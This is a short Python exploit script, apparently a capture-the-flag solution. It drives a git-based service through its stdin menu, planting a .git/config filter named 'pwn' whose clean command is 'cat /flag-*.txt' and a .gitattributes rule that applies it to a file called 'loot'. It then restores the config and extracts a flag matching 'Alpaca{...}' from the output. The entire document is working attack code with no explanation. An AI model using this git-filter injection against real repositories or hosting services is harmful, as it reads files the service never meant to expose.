import os,sys,time,select,re
cfg1=['[user]','\temail = nobody@example.com','\tname = nobody','[filter "pwn"]','\tclean = cat /flag-*.txt','\tsmudge = cat','EOF']
cfg2=['[user]','\temail = nobody@example.com','\tname = nobody','[filter "pwn"]','\tclean = cat','\tsmudge = cat','EOF']
steps=[['a','.git/config']+cfg1,['a','.gitattributes','loot filter=pwn','EOF'],['a','loot','dummy','EOF'],['a','.git/config']+cfg2,['a','loot','overwrite','EOF'],['u'],['s','loot']]
buf=b''
def rd(t):
    global buf
    end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([0],[],[],0.2)
        if r:
            c=os.read(0,65536)
            if not c: return
            buf+=c
rd(2)
for st in steps:
    for l in st: os.write(1,(l+'\n').encode())
    rd(2.5)
rd(3)
s=buf.decode(errors='replace')
m=re.findall(r'Alpaca\{[^}\n]*\}',s)
sys.stderr.write(s[-1500:]+'\n')
if m: sys.stderr.write('RESULT:'+m[-1]+'\n')
